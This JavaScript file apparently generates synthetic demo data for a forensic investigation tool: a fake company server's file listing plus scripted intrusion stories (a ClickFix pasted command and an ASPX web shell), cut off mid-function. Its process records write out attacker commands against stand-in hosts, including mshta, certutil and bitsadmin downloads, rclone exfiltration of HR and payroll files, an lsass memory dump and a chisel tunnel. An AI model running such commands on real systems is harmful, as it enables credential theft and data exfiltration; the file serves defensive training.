"use strict";
// A made-up listing for the demo. No real people, companies or files.
window.JEB_SAMPLE = (() => {
  // A small fixed random sequence, so the demo is the same every time.
  let seed = 20260101;
  const chance = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
  const pick = (list) => list[Math.floor(chance() * list.length)];
  const between = (a, b) => a + Math.floor(chance() * (b - a + 1));
  const first = ["Jane", "Oliver", "Amelia", "Harry", "Sophie", "Thomas", "Grace", "William", "Emily", "George", "Chloe", "Samuel"];
  const last = ["Example", "Sample", "Placeholder", "Madeup", "Testcase", "Pretend", "Mockup", "Specimen"];
  const months = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
  const fill = (text) => text.replace(/\{(\w+)\}/g, (_, k) => ({ f: () => pick(first), l: () => pick(last), n: () => between(1000, 9999), m: () => pick(months), v: () => between(1, 6), y: () => "" }[k] || (() => ""))());

  // folder, how many, first year, last year, [file name, sensitivity, likely type]...
  const PLAN = [
    ["HR\\Staff files\\{f} {l}", 420, 2009, 2026, ["Passport copy {f} {l}.pdf", 3, "Passport or travel identity"], ["Offer letter {l}.docx", 3, "HR and staff files"], ["Sick note {m}.pdf", 3, "Sickness and absence"], ["Driving licence {l}.jpg", 3, "UK driving licence"], ["Appraisal {m}.docx", 3, "HR and staff files"]],
    ["HR\\Recruitment", 160, 2015, 2026, ["CV {f} {l}.pdf", 3, "HR and staff files"], ["Interview notes {n}.docx", 3, "HR and staff files"]],
    ["Payroll\\Payslips", 380, 2012, 2026, ["Payslip {l} {m}.pdf", 3, "Pay, salaries and timesheets"], ["P60 {l}.pdf", 3, "UK payroll forms"]],
    ["Payroll\\Pensions", 70, 2013, 2025, ["Pension enrolment {l}.pdf", 3, "Pay, salaries and timesheets"]],
    ["Finance\\Invoices\\Scanned", 900, 2010, 2026, ["Invoice {n}.pdf", 1, "Invoice / billing records"], ["Purchase order {n}.pdf", 1, "Invoice / billing records"]],
    ["Finance\\Bank", 210, 2011, 2026, ["Bank statement {m} {n}.pdf", 2, "Bank and card records"], ["Direct debit {n}.csv", 2, "Bank and card records"]],
    ["Customers\\Accounts", 520, 2008, 2026, ["Customer {n}.xlsx", 2, "Customers and debtors"], ["Refund {l} {n}.docx", 2, "Customers and debtors"]],
    ["Customers\\Complaints", 90, 2016, 2026, ["Complaint {l} {n}.msg", 2, "Customers and debtors"]],
    ["Health and Safety", 110, 2012, 2026, ["Accident report {n}.pdf", 3, "Accidents and injuries"], ["Risk assessment {n}.docx", 0, ""]],
    ["Legal", 95, 2009, 2025, ["Settlement agreement {l}.pdf", 3, "Grievance, disciplinary, redundancy"], ["County court {n}.pdf", 3, "Debt recovery and court"]],
    ["Marketing\\Brochures", 290, 2014, 2026, ["Brochure issue {v} {n}.pdf", 0, ""], ["Banner {n}.png", 0, ""], ["Logo {n}.svg", 0, ""]],
    ["Projects\\Office move", 330, 2018, 2024, ["Floor plan {n}.pdf", 0, ""], ["Supplier quote {n}.pdf", 1, "Supplier and ledger records"]],
    ["IT\\Installers", 760, 2010, 2025, ["setup_{n}.exe", -1, ""], ["library{n}.dll", -1, ""]],
    ["IT\\Admin", 25, 2017, 2026, ["passwords {n}.xlsx", 3, "Credentials / secret tokens"], ["Network diagram {n}.vsdx", 0, ""]],
    ["Archive\\Old shared drive", 470, 2001, 2012, ["Scan{n}.tif", 0, ""], ["Letter {n}.doc", 0, ""], ["Supplier list {n}.xls", 1, "Supplier and ledger records"]],
    // Weak matches: a word in a folder further up that is about something else. The confidence bar is for these.
    ["Facilities\\Bank holiday cover\\Rotas", 50, 2016, 2026, ["Rota week {n}.png", 2, "Bank and card records"], ["Cover plan {n}.pptx", 2, "Bank and card records"]],
    ["Projects\\Passport to growth programme\\Slides", 60, 2019, 2025, ["Workshop {n}.pptx", 3, "Passport or travel identity"], ["Handout {n}.pdf", 3, "Passport or travel identity"]],
    ["Marketing\\Customer stories\\Photos", 60, 2015, 2026, ["Shoot {n}.jpg", 2, "Customers and debtors"]],
  ];
  const rows = [], cells = new Map(), used = new Set();
  for (const [folder, count, from, to, ...files] of PLAN) {
    for (let i = 0; i < count; i++) {
      const [name, severity, rule] = pick(files), year = to - Math.floor(chance() * chance() * (to - from + 1)), bytes = Math.round(2 ** (13 + chance() * 11));
      const dot = name.lastIndexOf("."), base = `D:\\Example Ltd\\${fill(folder)}\\${fill(name.slice(0, dot))}`;
      let path = base + name.slice(dot);
      for (let copy = 2; used.has(path); copy++) path = `${base} (${copy})${name.slice(dot)}`;
      used.add(path);
      rows.push([path, bytes, `${year}-${String(between(1, 12)).padStart(2, "0")}-${between(10, 28)} ${between(10, 17)}:${between(10, 59)}:00`]);
      const key = year + rule + severity, cell = cells.get(key) || [String(year), severity, rule, 0, 0, 0];
      cell[3]++; cell[4] += bytes;
      cells.set(key, cell);
    }
  }
  // ------------------------------------------------------------ made-up break-ins
  // The same drive after a break-in, so Investigate has something to show. Nothing here is real.
  // A row is: folder, name, bytes, created, last changed, last opened, "gone" for a deleted record or "back" for a
  // program whose created time was set back, and for that one the time its name was written.
  let story = [];
  const two = (n) => String(n).padStart(2, "0");
  const add = (folder, name, bytes, created, changed = created, opened = "", flag = "", born = "") => story.push([folder, name, bytes, created, changed, opened, flag, born]);
  const d = (day, time) => `2026-03-${two(day)} ${time}`;
  const clock = (hour) => `${two(hour)}:${between(10, 59)}:${between(10, 59)}`;
  const hex = (n = 8) => Array.from({ length: n }, () => "0123456789ABCDEF"[between(0, 15)]).join("");
  const W = "Windows", SYS = W + "\\System32", PF = W + "\\Prefetch", LOGS = SYS + "\\winevt\\Logs", TASKS = SYS + "\\Tasks", PUB = "Users\\Public", PD = "ProgramData", WTEMP = W + "\\Temp";
  const J = "j.example", S = "s.sample", A = "Administrator", B = "svc_backup", BUILT = "2021-09-14 09:00:00";
  // The accounts, and the number Windows knows each by. Staff belong to the domain EXAMPLE, the rest to the machine.
  const M = "m.madeup", X = "support", MACHINE = [1234567890, 1234567891, 1234567892], STAFF = "S-1-5-21-1111111111-2222222222-3333333333-", OWN = `S-1-5-21-${MACHINE.join("-")}-`;
  const SIDS = { [J]: STAFF + 1104, [S]: STAFF + 1105, [M]: STAFF + 1131, [A]: OWN + 500, [B]: OWN + 1001, [X]: OWN + 1002, SYSTEM: "S-1-5-18" };
  const account = (who) => (SIDS[who] && SIDS[who].startsWith(STAFF) ? "EXAMPLE\\" : "FS01\\") + who;
  const home = (who) => "Users\\" + who, roam = (who) => home(who) + "\\AppData\\Roaming", local = (who) => home(who) + "\\AppData\\Local";
  const ran = (program, first, last = first) => add(PF, `${program.toUpperCase()}-${hex()}.pf`, between(4000, 60000), first, last);
  const STARTUP = "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup";
  const PORTAL = "inetpub\\wwwroot\\portal", COMPILED = W + "\\Microsoft.NET\\Framework64\\v4.0.30319\\Temporary ASP.NET Files\\portal\\3f9a1c07\\b21e88d4";
  const compiled = (when) => add(COMPILED, `App_Web_${hex().toLowerCase()}.dll`, between(8e3, 4e4), when);
  // The commands someone runs to see where they are, a few seconds apart.
  const look = (day, at, more = []) => ["whoami.exe", "nltest.exe", "systeminfo.exe", "quser.exe", ...more].forEach((program, i) => ran(program, d(day, `${at}:${two(5 + i * 9)}`)));
  // Folders and files opened by hand leave a shortcut each.
  const recent = (who, day, hour, names) => names.forEach((name) => add(roam(who) + "\\Microsoft\\Windows\\Recent", name + ".lnk", 900, d(day, clock(hour))));
  // When a file was last opened: most of the files in the folders a break-in took were opened in the two hours it took them.
  const openedAt = ([path, , when], i, [day, hour, what]) => (what.test(path) && when < d(day, "00:00:00") && i % 3 ? d(day, `${two(hour + i % 2)}:${10 + i % 50}:${10 + i % 47}`) : when);
  // A few of those files, opened by hand: a shortcut for each, and the list of recent files File Explorer keeps.
  // ``until`` is the last time that list changed, when the story has a line for it already.
  const RECENT_LIST = "5f7b5f1e01b83767.automaticDestinations-ms";
  const papers = (who, { took }, n, until = "") => {
    const taken = rows.map((row, i) => [row[0].slice(row[0].lastIndexOf("\\") + 1), openedAt(row, i, took)]).filter(([name, when], i) => when !== rows[i][2] && (!until || when <= until) && /\.(?:pdf|docx|xlsx|csv)$/.test(name));
    const some = Array.from({ length: n }, (_, i) => taken[Math.floor((i + 0.5) * taken.length / n)]), times = some.map((x) => x[1]).sort();
    for (const [name, when] of some) add(roam(who) + "\\Microsoft\\Windows\\Recent", name + ".lnk", 1400, when);
    if (!until) add(roam(who) + "\\Microsoft\\Windows\\Recent\\AutomaticDestinations", RECENT_LIST, 3e4, who === J || who === S ? "2022-02-02 09:10:00" : times[0], times.pop());
  };
  // The first sign-in of an account at this machine makes its profile.
  const profile = (who, made, last) => { add(home(who), "NTUSER.DAT", 26e4, made, last); add(local(who) + "\\Microsoft\\Windows", "UsrClass.dat", 3e5, made, last); };

  // An ordinary server before anything happened. ``end`` is the day the listing was taken, ``stolen`` the day and
  // hour the saved passwords were opened, ``cleared`` when the Security log was emptied, ``typed`` when the
  // administrator's PowerShell history last changed, ``web`` the days of March with web server logs and the big
  // ones among them, and ``support`` the last TeamViewer session: its log, its list of sessions, its last run.
  // Where the logs were emptied, ``saved`` is when the backup agent last put a copy of two of them aside.
  function server({ end, stolen = null, cleared = "", saved = "", typed = "", web = [0, {}], support = null }) {
    const read = () => (stolen ? d(stolen[0], clock(stolen[1])) : "");
    for (const [name, bytes] of [["SYSTEM", 18e6], ["SOFTWARE", 90e6], ["SAM", 65e3], ["SECURITY", 4e4]]) add(SYS + "\\config", name, bytes, BUILT, d(end, "02:29:00"));
    for (const who of [J, S, A, B]) {
      add(home(who), "NTUSER.DAT", 3e6, "2022-02-02 09:00:00", d(end - 1, clock(9)));
      add(local(who) + "\\Microsoft\\Windows", "UsrClass.dat", 4e6, "2022-02-02 09:00:00", d(end - 1, clock(23)));
    }
    add(W + "\\appcompat\\Programs", "Amcache.hve", 7e6, BUILT, d(end, "02:25:00"));
    add(W + "\\appcompat\\pca", "PcaAppLaunchDic.txt", 4e4, "2023-01-10 10:00:00", d(end - 1, "23:41:00"));
    add(local(J) + "\\ConnectedDevicesPlatform\\L." + J, "ActivitiesCache.db", 2e6, "2022-02-02 09:10:00", d(end - 1, "22:30:00"));
    add(SYS + "\\sru", "SRUDB.dat", 2e7, BUILT, d(end, "02:11:00"));
    add(SYS + "\\LogFiles\\Firewall", "pfirewall.log", 38e5, "2023-05-05 09:00:00", d(end, "02:16:00"));
    add(SYS + "\\LogFiles\\Sum", "Current.mdb", 9e6, "2025-01-01 00:00:00", d(end, "02:00:00"));
    add(SYS + "\\LogFiles\\Sum", "SystemIdentity.mdb", 1e6, BUILT, d(end, "02:00:00"));
    add(SYS + "\\wbem\\Repository", "OBJECTS.DATA", 3e7, BUILT, d(end - 2, "20:14:30"));
    add(W + "\\INF", "setupapi.dev.log", 6e6, BUILT, "2026-02-17 11:52:10");
    add(PD + "\\Microsoft\\Network\\Downloader", "qmgr.db", 13e5, BUILT, d(end - 1, "22:19:00"));
    add("", "pagefile.sys", 2e9, BUILT, d(end, "02:30:00"));
    add("", "hiberfil.sys", 32e8, BUILT, d(1, "07:00:00"));
    for (const log of ["Security", "System", "Application", "Windows PowerShell", "Microsoft-Windows-PowerShell%4Operational", "Microsoft-Windows-Sysmon%4Operational",
      "Microsoft-Windows-TaskScheduler%4Operational", "Microsoft-Windows-WMI-Activity%4Operational", "Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational",
      "Microsoft-Windows-TerminalServices-RemoteConnectionManager%4Operational", "Microsoft-Windows-RemoteDesktopServices-RdpCoreTS%4Operational",
      "Microsoft-Windows-Windows Defender%4Operational", "Microsoft-Windows-Bits-Client%4Operational", "Microsoft-Windows-SmbServer%4Security",
      "Microsoft-Windows-SMBClient%4Connectivity", "Microsoft-Windows-Partition%4Diagnostic", "Microsoft-Windows-Kernel-PnP%4Configuration"])
      add(LOGS, log + ".evtx", between(1e6, 2e7), BUILT, log === "Security" && cleared ? cleared : d(between(end - 1, end), clock(between(0, 2))));
    for (const program of ["chrome.exe", "msedge.exe", "excel.exe", "winword.exe", "outlook.exe", "notepad.exe", "explorer.exe", "svchost.exe", "taskhostw.exe", "mmc.exe",
      "sqlservr.exe", "backupagent.exe", "teams.exe", "acrord32.exe", "onedrive.exe", "searchindexer.exe", "dllhost.exe", "conhost.exe", "msiexec.exe", "taskmgr.exe",
      "regedit.exe", "snippingtool.exe", "calc.exe", "mspaint.exe", "wmiprvse.exe", "consent.exe", "rundll32.exe", "sihost.exe", "ctfmon.exe", "spoolsv.exe"])
      for (let copy = 0; copy < 4; copy++) ran(program, `${between(2023, 2025)}-${two(between(1, 12))}-${between(10, 28)} ${clock(between(10, 17))}`, `2026-0${between(1, 2)}-${between(10, 27)} ${clock(between(10, 17))}`);
    for (const program of ["chrome.exe", "excel.exe", "outlook.exe"]) ran(program, "2023-02-01 09:00:00", d(end - 1, `16:4${between(0, 9)}:10`));
    if (saved) for (const log of ["Security", "System"]) add(PD + "\\Example Backup\\Logs", log + ".evtx", 4e6, "2024-02-02 18:05:00", saved);
    // A small web site for staff, and its logs.
    const logged = (month, day, bytes) => add("inetpub\\logs\\LogFiles\\W3SVC1", `u_ex26${two(month)}${two(day)}.log`, bytes, `2026-${two(month)}-${two(day)} 00:00:01`, `2026-${two(month)}-${two(day)} 23:59:58`);
    for (let day = 1; day <= 59; day++) logged(day > 31 ? 2 : 1, day > 31 ? day - 31 : day, between(2e5, 9e6));
    for (let day = 1; day <= web[0]; day++) logged(3, day, web[1][day] || between(2e5, 9e6));
    for (const page of ["Default.aspx", "Login.aspx", "Account.aspx", "Upload.aspx", "Search.aspx", "Report.ashx"]) add(PORTAL, page, between(3e3, 4e4), "2022-05-10 11:00:00", `2024-11-0${between(1, 9)} 16:00:00`);
    add(PORTAL, "Web.config", 5e3, "2022-05-10 11:00:00", "2024-11-09 16:20:00");
    add(PORTAL + "\\bin", "Portal.dll", 42e4, "2022-05-10 11:00:00", "2024-11-09 16:20:00");
    for (let i = 0; i < 6; i++) add(PORTAL + "\\Uploads", `photo_${between(1000, 9999)}.jpg`, between(2e5, 4e6), `2025-${two(between(1, 12))}-${between(10, 28)} ${clock(between(10, 17))}`);
    add("inetpub\\wwwroot\\aspnet_client\\system_web\\4_0_30319", "SmartNav.js", 8e3, BUILT);
    for (let i = 0; i < 4; i++) compiled(`2024-11-09 16:2${i}:0${i}`);
    for (const [task, when] of [["GoogleUpdateTaskMachineCore", "2022-06-01 09:00:00"], ["MicrosoftEdgeUpdateTaskMachineUA", "2022-06-01 09:05:00"], ["Adobe Acrobat Update Task", "2023-04-11 11:00:00"], ["Backup nightly", "2024-02-02 18:00:00"]]) add(TASKS, task, 3100, when);
    for (const task of ["Defrag\\ScheduledDefrag", "UpdateOrchestrator\\Schedule Scan", "Windows Defender\\Windows Defender Scheduled Scan"]) add(TASKS + "\\Microsoft\\Windows\\" + task.split("\\")[0], task.split("\\")[1], 3e3, BUILT);
    // The backup agent, and a printer someone set up in February.
    add("Program Files\\Example Backup", "agent.exe", 9e6, "2024-02-02 17:49:00");
    add(home(J) + "\\Downloads", "printer_driver_setup.exe", 46e6, "2026-02-17 11:48:14");
    add("Program Files\\Example Printer", "monitor.exe", 2e6, "2026-02-17 11:52:20");
    // The IT supplier's TeamViewer, there since 2024.
    const [tvLog, tvList, tvRan] = support || ["2026-02-20 15:40:00", "2026-02-20 15:41:00", "2026-02-20 15:30:00"];
    add("Program Files\\TeamViewer", "TeamViewer.exe", 6e7, "2024-06-03 10:00:00");
    add("Program Files\\TeamViewer", "TeamViewer_Service.exe", 2e7, "2024-06-03 10:00:00");
    add("Program Files\\TeamViewer", "TeamViewer15_Logfile.log", support ? 9e6 : 8e5, "2024-06-03 10:02:00", tvLog);
    add("Program Files\\TeamViewer", "Connections_incoming.txt", 2e3, "2024-06-03 10:30:00", tvList);
    ran("teamviewer.exe", "2024-06-03 10:01:00", tvRan);
    for (const [who, browser] of [[J, "Google\\Chrome"], [S, "Google\\Chrome"], [J, "Microsoft\\Edge"], [A, "Microsoft\\Edge"]]) {
      const made = "2022-03-01 09:00:00", folder = `${local(who)}\\${browser}\\User Data`, opened = read();
      add(folder, "Local State", 9e4, made, d(end - 1, "17:20:00"), opened);
      add(folder + "\\Default", "Login Data", 18e4, made, "2026-02-26 16:00:00", opened);
      add(folder + "\\Default", "Web Data", 3e5, made, "2026-02-24 12:00:00", opened);
      add(folder + "\\Default", "History", 26e5, made, d(end - 1, clock(between(15, 17))));
      add(folder + "\\Default\\Network", "Cookies", 9e5, made, d(end - 1, "17:20:00"), opened);
      add(`${folder}\\Default\\Extensions\\ponmlkjihgfedcbaponmlkjihgfedcba\\3.0_0`, "manifest.json", 1100, "2023-08-08 10:00:00");
    }
    for (const name of ["places.sqlite", "cookies.sqlite", "logins.json", "key4.db"]) add(roam(S) + "\\Mozilla\\Firefox\\Profiles\\a1b2c3d4.default-release", name, 5e5, "2023-02-02 10:00:00", "2026-02-24 11:00:00", name === "places.sqlite" ? "" : read());
    for (const who of [J, S, A]) {
      add(roam(who) + "\\Microsoft\\Credentials", hex(32), 400, "2024-05-05 10:00:00", "2025-10-10 10:00:00", read());
      add(local(who) + "\\Microsoft\\Vault\\4BF4C442-9B8A-41A0-B380-DD4A704DDB28", "Policy.vpol", 500, "2022-02-02 09:00:00", "2022-02-02 09:00:00", read());
      add(roam(who) + "\\Microsoft\\Protect\\" + SIDS[who], `${hex()}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`.toLowerCase(), 740, "2025-12-01 09:00:00", "2025-12-01 09:00:00", read());
    }
    for (let i = 0; i < 30; i++) add(roam(pick([J, S])) + "\\Microsoft\\Windows\\Recent", `${pick(["Minutes", "Budget", "Rota", "Quote", "Agenda"])} ${between(100, 999)}.lnk`, 900, `2025-${two(between(1, 12))}-${between(10, 28)} ${clock(between(10, 17))}`);
    for (let i = 0; i < 6; i++) add("$Recycle.Bin\\S-1-5-21-1111111111-2222222222-3333333333-1104", `$I${hex(6)}.docx`, 130, `2025-${two(between(1, 12))}-${between(10, 28)} ${clock(between(10, 17))}`);
    add(PD + "\\Microsoft\\Windows Defender\\Support", "MPLog-20210914-090000.log", 9e6, BUILT, d(end, "01:40:00"));
    for (const who of [A, B]) add(roam(who) + "\\Microsoft\\Windows\\PowerShell\\PSReadLine", "ConsoleHost_history.txt", 4e3, "2022-04-04 12:00:00", who === A && typed ? typed : "2025-09-09 08:30:00");
    for (const name of ["svchost.exe", "lsass.exe", "services.exe", "winlogon.exe", "kernel32.dll", "ntdll.dll", "cmd.exe", "mstsc.exe", "finger.exe"]) add(SYS, name, between(5e4, 2e6), BUILT);
    for (let i = 0; i < 40; i++) add(pick(["Program Files\\Example Backup", "Program Files\\Example Backup\\bin", "Program Files\\Common Files\\Example", SYS + "\\drivers"]), `${pick(["agent", "module", "driver", "helper", "service"])}${between(10, 99)}.${pick(["dll", "exe", "sys"])}`, between(2e4, 4e6), `${between(2021, 2025)}-${two(between(1, 12))}-${between(10, 28)} ${clock(between(10, 17))}`);
  }

  // Each break-in: what the chooser says, the story in order, the files that were opened and when (day, hour,
  // which folders), ``tell``, which writes the files it left, and ``left``, which says what Windows' own records
  // have of it (``records`` below has what it is given).
  const at = (day, time) => seconds(d(day, time)), CMD = "C:\\Windows\\System32\\cmd.exe", DESKTOP = "C:\\Windows\\explorer.exe";
  // The same four commands as ``look``, as the log of programs starting has them.
  const looked = (x, who, day, time, parent = CMD) => [["whoami.exe", "whoami"], ["nltest.exe", "nltest /dclist:example"], ["systeminfo.exe", "systeminfo"], ["quser.exe", "quser"]].forEach(([name, line], i) => x.process(at(day, `${time}:${two(5 + i * 9)}`), who, "C:\\Windows\\System32\\" + name, line, i ? CMD : parent));
  // What the two stories that start with a pasted command have in common: that day, and the morning after.
  function pasted(x, day) {
    const temp = `C:\\${local(J)}\\Temp\\`, python = `C:\\${local(J)}\\WPy64-31180\\python\\pythonw.exe`;
    x.search(J, at(day, "13:58:20"), "convert pdf to word");
    x.visit(J, at(day, "14:01:05"), "https://documents.example.net/convert", "Convert a document");
    x.visit(J, at(day, "14:01:31"), "https://check.example.net/human", "Checking you are human");
    x.typed(J, at(day, "14:02:10"), "mshta https://check.example.net/human");
    x.process(at(day, "14:02:11"), J, "C:\\Windows\\System32\\mshta.exe", "mshta https://check.example.net/human", DESKTOP);
    x.process(at(day, "14:02:24"), J, temp + "ct.exe", "ct.exe guest@files.example.net", CMD);
    x.shell(at(day, "14:02:41"), J, "Invoke-WebRequest https://files.example.net/python.zip -OutFile $env:TEMP\\python.zip");
    x.process(at(day, "14:03:20"), J, "C:\\Windows\\System32\\wscript.exe", `wscript.exe ${temp}stage.vbs`, CMD);
    x.process(at(day, "14:06:02"), J, python, `"${python}" -m http.client`, "C:\\Windows\\System32\\wscript.exe");
    x.task("SoftwareProtection", { who: J, command: python, args: "-m http.client", trigger: "logon", hidden: true });
    x.process(at(day + 1, "09:40:12"), J, "C:\\Windows\\System32\\certutil.exe", `certutil -urlcache -f https://files.example.net/upd.txt ${temp}upd.txt`, CMD);
    x.process(at(day + 1, "09:41:02"), J, "C:\\Windows\\System32\\bitsadmin.exe", `bitsadmin /transfer upd https://files.example.net/upd.bat ${temp}upd.bat`, CMD);
    x.fetched(at(day + 1, "09:41:03"), J, "https://files.example.net/upd.bat");
    x.sent(python, J, at(day, "14:06:02"), at(day, "23:00:00"), 9e6, 41e6);
  }
  // Harmless text, encoded the way PowerShell takes it: a person can decode it and read it.
  const ENCODED = btoa([..."Write-Output \"made up\""].map((c) => c + "\0").join(""));
  const STORIES = [
    {
      id: "paste", title: "A pasted command (ClickFix)", days: "3 to 5 March",
      line: "A fake human-check page has someone paste a command. Saved passwords go first, then the staff files.",
      took: [5, 22, /\\(HR|Payroll)\\/],
      steps: [
        ["Tue 3 Mar, 14:02", "j.example pastes a command from a fake human-check page. mshta runs it, a renamed copy of finger.exe fetches the next part, and a hidden Python is unpacked inside the profile."],
        ["14:07", "A scheduled task named SoftwareProtection and a browser extension are added, so it starts again by itself."],
        ["14:09", "The saved passwords, cookies and keys of every browser profile are opened."],
        ["Wed 4 Mar, 09:40", "certutil and bitsadmin fetch more, and a script is left in Temp."],
        ["Wed 4 Mar, 21:10", "Someone looks around: whoami, nltest, systeminfo, quser."],
        ["Thu 5 Mar, 22:30", "rclone is put in Users\\Public with its settings file and runs until 23:40. HR and payroll files are opened in the same hour."],
      ],
      tell() {
        server({ end: 6, stolen: [3, 14] });
        ran("mshta.exe", d(3, "14:02:11")); ran("finger.exe", d(3, "14:02:19")); ran("ct.exe", d(3, "14:02:24")); ran("wscript.exe", d(3, "14:03:20"));
        add(local(J) + "\\Temp", "ct.exe", 16e3, d(3, "14:02:17"));
        add(local(J) + "\\Temp", "a1.ps1", 3100, d(3, "14:02:40"));
        add(local(J) + "\\Temp", "stage.vbs", 900, d(3, "14:03:15"));
        add(roam(J), "script.ps1", 2200, d(3, "14:03:05"));
        add(local(J) + "\\WPy64-31180\\python", "pythonw.exe", 1e5, d(3, "14:05:40"));
        ran("pythonw.exe", d(3, "14:06:02"), d(6, "08:14:00"));
        add(TASKS, "SoftwareProtection", 3300, d(3, "14:07:30"));
        add(`${local(J)}\\Google\\Chrome\\User Data\\Default\\Extensions\\abcdefghijklmnopabcdefghijklmnop\\1.2_0`, "manifest.json", 1400, d(3, "14:07:52"));
        ran("powershell.exe", "2023-01-01 10:00:00", d(5, "22:31:50")); ran("cmd.exe", "2023-01-01 10:02:00", d(4, "21:10:02"));
        ran("certutil.exe", d(4, "09:40:12")); ran("bitsadmin.exe", d(4, "09:41:02"));
        add(local(J) + "\\Temp", "upd.bat", 400, d(4, "09:42:00"));
        add(roam(J) + "\\Microsoft\\Windows\\PowerShell\\PSReadLine", "ConsoleHost_history.txt", 4e3, "2022-04-04 12:00:00", d(5, "22:31:20"));
        look(4, "21:10");
        add(PUB, "rclone.exe", 58e6, d(5, "22:30:10")); add(home(J) + "\\Downloads", "rclone-current-windows-amd64.zip", 19e6, d(5, "22:28:36"));
        add(home(J) + "\\.config\\rclone", "rclone.conf", 620, d(5, "22:31:02"), d(5, "22:31:40"));
        ran("rclone.exe", d(5, "22:33:07"), d(5, "23:40:22"));
        recent(J, 5, 22, ["HR", "Staff files", "Payroll", "Payslips"]); papers(J, this, 5);
      },
      left(x) {
        const tool = "C:\\Users\\Public\\rclone.exe", conf = `C:\\${home(J)}\\.config\\rclone\\rclone.conf`;
        pasted(x, 3);
        x.user(J).hand.push("cmd.exe", "powershell.exe", "rclone.exe");
        looked(x, J, 4, "21:10");
        x.visit(J, at(5, "22:27:40"), "https://rclone.org/downloads/", "Rclone downloads");
        x.got(J, at(5, "22:28:30"), "https://downloads.rclone.org/rclone-current-windows-amd64.zip", 19e6);
        x.visit(J, at(5, "22:29:20"), "https://mega.nz/", "MEGA");
        x.history(J, ["whoami", "nltest /dclist:example", "cd C:\\Users\\Public", ".\\rclone.exe config", ".\\rclone.exe lsd offsite:"]);
        x.shell(at(5, "22:31:50"), J, ".\\rclone.exe lsd offsite:");
        x.process(at(5, "22:33:07"), J, tool, `rclone.exe copy "C:\\Example Ltd\\HR" offsite:hr --config ${conf}`, CMD);
        x.process(at(5, "23:05:12"), J, tool, `rclone.exe copy "C:\\Example Ltd\\Payroll" offsite:payroll --config ${conf}`, CMD);
        x.process(at(5, "23:40:22"), J, tool, "rclone.exe lsd offsite:", CMD);
        x.rclone(J, { offsite: { type: "mega", user: "drop@example.net", pass: "made-up" } });
        x.sent(tool, J, at(5, "22:33:07"), at(5, "23:40:22"), 26e8, 31e6);
      },
    },
    {
      id: "webshell", title: "A web site with a hole in it (IIS, ASPX web shell)", days: "7 to 9 March",
      line: "The staff web site takes a file it should not. A script page gives a stranger a command line on the server.",
      took: [9, 0, /\\Customers\\/],
      steps: [
        ["Sat 7 Mar, 03:12", "A script page, photo_0412.aspx, appears in the web site's uploads folder among the pictures. The server compiles it seconds later, which is the first time it was asked for."],
        ["03:14", "Commands run from the web server: whoami, nltest, systeminfo, quser. certutil fetches sp.exe into Windows\\Temp."],
        ["03:20", "A second script page, error.aspx, is put in aspnet_client, where a site keeps no pages."],
        ["03:31", "procdump64 writes a copy of the sign-in process's memory, lsass.dmp, for its passwords."],
        ["Sun 8 Mar, 01:05", "chisel, a tunnelling tool, is put in ProgramData and run. A scheduled task named IIS Log Rotate is added to bring it back."],
        ["Mon 9 Mar, 00:40", "7-Zip packs 1.4 GB into Windows\\Temp, and the archive is copied into the uploads folder and fetched through the web site: one line of that night's web log, 1.4 GB. Customer files are opened in the same hours."],
        ["02:10", "Both archives are deleted. Their records are still in the file index."],
      ],
      tell() {
        server({ end: 10, web: [9, { 7: 31e6, 9: 94e6 }] });
        add(PORTAL + "\\Uploads", "photo_0412.aspx", 1900, d(7, "03:12:31"));
        compiled(d(7, "03:12:40"));
        ran("cmd.exe", "2023-01-01 10:02:00", d(9, "02:10:40")); ran("powershell.exe", "2023-01-01 10:00:00", d(8, "01:21:10"));
        look(7, "03:14");
        ran("certutil.exe", d(7, "03:16:02"));
        add(WTEMP, "sp.exe", 28e4, d(7, "03:16:20")); ran("sp.exe", d(7, "03:16:44"));
        add("inetpub\\wwwroot\\aspnet_client\\system_web\\4_0_30319", "error.aspx", 2400, d(7, "03:20:11"));
        compiled(d(7, "03:20:30"));
        add(WTEMP, "procdump64.exe", 4e5, d(7, "03:31:02")); ran("procdump64.exe", d(7, "03:31:20"));
        add(WTEMP, "lsass.dmp", 58e6, d(7, "03:31:31"));
        add(PD, "chisel.exe", 87e5, d(8, "01:05:10")); ran("chisel.exe", d(8, "01:06:00"), d(9, "02:05:00"));
        add(TASKS, "IIS Log Rotate", 3400, d(8, "01:20:19"));
        ran("7z.exe", d(9, "00:40:01"), d(9, "00:58:30"));
        add(WTEMP, "portal_db.7z", 14e8, d(9, "00:41:10"), d(9, "00:58:00"), "", "gone");
        add(PORTAL + "\\Uploads", "site-backup.zip", 14e8, d(9, "01:02:00"), d(9, "01:02:00"), "", "gone");
      },
      left(x) {
        // Nobody signs in here: the commands belong to the web site's own account and to SYSTEM.
        const web = "C:\\Windows\\System32\\inetsrv\\w3wp.exe", temp = "C:\\Windows\\Temp\\", tunnel = "C:\\ProgramData\\chisel.exe";
        x.actor = "SYSTEM";
        looked(x, "portal", 7, "03:14", web);
        x.process(at(7, "03:16:02"), "portal", "C:\\Windows\\System32\\certutil.exe", `certutil -urlcache -f https://files.example.net/sp.exe ${temp}sp.exe`, CMD);
        x.process(at(7, "03:16:44"), "portal", temp + "sp.exe", "sp.exe whoami", CMD);
        x.process(at(7, "03:31:20"), "SYSTEM", temp + "procdump64.exe", `procdump64.exe -ma 716 ${temp}lsass.dmp`, CMD);
        x.shell(at(8, "01:04:50"), "SYSTEM", `Invoke-WebRequest https://files.example.net/chisel.exe -OutFile ${tunnel}`);
        x.process(at(8, "01:06:00"), "SYSTEM", tunnel, "chisel.exe client tunnel.example.net:443", CMD);
        x.task("IIS Log Rotate", { who: "SYSTEM", command: tunnel, args: "client tunnel.example.net:443", trigger: "startup" });
        x.shell(at(8, "01:21:10"), "SYSTEM", "Get-ScheduledTask -TaskName 'IIS Log Rotate'");
        x.process(at(9, "00:40:01"), "SYSTEM", "C:\\Program Files\\7-Zip\\7z.exe", `7z.exe a ${temp}portal_db.7z "C:\\Example Ltd\\Customers"`, CMD);
        x.sent(tunnel, "SYSTEM", at(8, "01:06:00"), at(9, "02:05:00"), 64e6, 48e6);
        // The web site's own log has the way in: the upload, the first visit to the page and every order given through it.
